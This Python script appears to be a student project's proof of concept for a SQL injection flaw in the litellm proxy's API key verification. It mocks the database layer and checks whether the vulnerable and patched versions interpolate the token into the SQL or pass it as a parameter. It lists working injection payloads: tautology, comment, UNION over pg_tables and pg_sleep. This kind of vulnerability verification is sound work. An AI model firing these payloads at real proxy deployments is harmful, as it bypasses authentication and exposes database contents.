#!/usr/bin/env python3
"""
Real-package PoC for CVE-2026-42208 (SQL Injection in litellm proxy API key verification)
Targets: litellm==1.83.6  (vulnerable)
         litellm==1.83.7  (patched)

What this tests:
  - The f-string interpolation at litellm/proxy/utils.py::PrismaClient.get_data()
    when query_type=="find_unique" and table_name=="combined_view"
    VULN:   WHERE v.token = '{token}'   <- token value injected raw
    FIXED:  WHERE v.token = $1          <- parameterised, hashed_token passed as arg

The PoC does NOT require a live PostgreSQL database.  It monkey-patches the
_query_first_with_cached_plan_fallback method so we can inspect the SQL string
that would be sent to the database, and verify whether it contains the injected
payload (vulnerable) or a placeholder (patched).
"""
import sys, asyncio, importlib, os, json, logging, datetime, re

LOG_PATH = os.path.expanduser("~/fyp/logs/pipeline.log")
os.makedirs(os.path.dirname(LOG_PATH), exist_ok=True)

def wazuh_event(stage, cve, status, detail, extra=None):
    event = {
        "timestamp": datetime.datetime.utcnow().isoformat() + "Z",
        "cve": cve,
        "stage": stage,
        "status": status,
        "detail": detail,
    }
    if extra:
        event.update(extra)
    line = json.dumps(event)
    with open(LOG_PATH, "a") as f:
        f.write(line + "\n")
    print(f"[EVENT] {line}")

CAPTURED_SQL = []
CAPTURED_ARGS = []

async def _mock_query_first(*args, **kwargs):
    if args:
        CAPTURED_SQL.append(args[0])
    if len(args) > 1:
        CAPTURED_ARGS.append(args[1:])
    else:
        CAPTURED_ARGS.append(())
    return None

def load_proxy_utils():
    try:
        import litellm.proxy.utils as pu
        return pu
    except Exception as e:
        print(f"[ERROR] Cannot import litellm.proxy.utils: {e}")
        sys.exit(1)

async def run_sqli_test(proxy_utils_mod, payload, label):
    PrismaClient = proxy_utils_mod.PrismaClient

    class _FakePrismaDB:
        pass

    client = PrismaClient.__new__(PrismaClient)
    client.db = _FakePrismaDB()
    client.database_url = "postgresql://fake/fake"
    client.database_connection_pool_timeout = 60
    client._query_first_with_cached_plan_fallback = _mock_query_first

    CAPTURED_SQL.clear()
    CAPTURED_ARGS.clear()

    try:
        await client.get_data(
            token=payload,
            table_name="combined_view",
            query_type="find_unique",
        )
    except Exception:
        pass

    if not CAPTURED_SQL:
        return None

    sql = CAPTURED_SQL[0]
    args = CAPTURED_ARGS[0] if CAPTURED_ARGS else ()
    return {"label": label, "sql": sql, "args": list(args)}

def analyse(result, payload, cve):
    if result is None:
        return {
            "verdict": "NO_SQL_CAPTURED",
            "injected": False,
            "payload_in_sql": False,
            "parameterised": False,
        }
    sql = result["sql"]
    payload_in_sql = payload in sql or payload.split("'")[0] in sql
    parameterised = "$1" in sql or "?" in sql
    injected = payload_in_sql and not parameterised
    where_clause = ""
    if "WHERE" in sql:
        where_clause = sql[sql.find("WHERE"):sql.find("WHERE")+120]
    return {
        "verdict": "EXPLOITABLE" if injected else ("PATCHED" if parameterised else "UNKNOWN"),
        "injected": injected,
        "payload_in_sql": payload_in_sql,
        "parameterised": parameterised,
        "sql_snippet": where_clause,
    }

async def main():
    cve = "CVE-2026-42208"
    version_info = {}
    try:
        import pkg_resources
        version_info["litellm"] = pkg_resources.get_distribution("litellm").version
    except Exception:
        pass

    wazuh_event("stage3_real_pkg", cve, "START", "Real-package SQLi test started",
                {"litellm_version": version_info.get("litellm", "unknown")})

    pu = load_proxy_utils()

    vuln_file = pu.__file__
    with open(vuln_file) as f:
        source = f.read()
    m = re.search(r"WHERE v\.token = (.+)", source)
    vuln_line_text = m.group(0) if m else "(not found)"

    payloads = [
        ("benign",          "sk-normal-api-key-12345"),
        ("sqli_tautology",  "' OR '1'='1"),
        ("sqli_comment",    "' OR 1=1 --"),
        ("sqli_union",      "' UNION SELECT null, null, null, null FROM pg_tables --"),
        ("sqli_time_blind", "'; SELECT pg_sleep(5) --"),
    ]

    results = []
    for label, payload in payloads:
        wazuh_event("stage3_real_pkg", cve, "PROBE",
                    f"Testing payload: {label}",
                    {"payload_label": label})
        res = await run_sqli_test(pu, payload, label)
        analysis = analyse(res, payload, cve)
        analysis["label"] = label
        analysis["payload"] = payload
        results.append(analysis)
        status = "EXPLOITABLE" if analysis["injected"] else "SAFE"
        wazuh_event("stage3_real_pkg", cve, status,
                    f"Payload '{label}': {analysis['verdict']}",
                    {
                        "payload_label": label,
                        "verdict": analysis["verdict"],
                        "payload_in_sql": analysis["payload_in_sql"],
                        "parameterised": analysis["parameterised"],
                        "sql_snippet": analysis.get("sql_snippet", ""),
                    })

    exploitable = [r for r in results if r["injected"]]
    overall = "EXPLOITED" if exploitable else "NOT_EXPLOITED"

    summary = {
        "litellm_version": version_info.get("litellm", "unknown"),
        "vuln_line": vuln_line_text,
        "total_payloads": len(payloads),
        "exploitable": len(exploitable),
        "exploitable_labels": [r["label"] for r in exploitable],
        "results": results,
    }

    wazuh_event("stage3_real_pkg", cve, overall,
                f"Real-package test complete: {len(exploitable)}/{len(payloads)} payloads injected",
                summary)

    evidence_path = os.path.expanduser(
        "~/fyp/reports/CVE-2026-42208/real_pkg_evidence.json"
    )
    with open(evidence_path, "w") as f:
        json.dump(summary, f, indent=2)

    print(f"\n{'='*60}")
    print(f"CVE-2026-42208 Real-Package Test  |  litellm {version_info.get('litellm','?')}")
    print(f"Vulnerable line: {vuln_line_text}")
    print(f"{'='*60}")
    for r in results:
        icon = "EXPLOITABLE" if r["injected"] else "SAFE      "
        print(f"  [{icon}] {r['label']:30s}  in_sql={r['payload_in_sql']}  param={r['parameterised']}")
        if r.get("sql_snippet"):
            print(f"           sql: {r['sql_snippet']}")
    print(f"\nOverall: {overall}")
    print(f"Evidence: {evidence_path}")
    print(f"Wazuh log: {LOG_PATH}")

if __name__ == "__main__":
    asyncio.run(main())
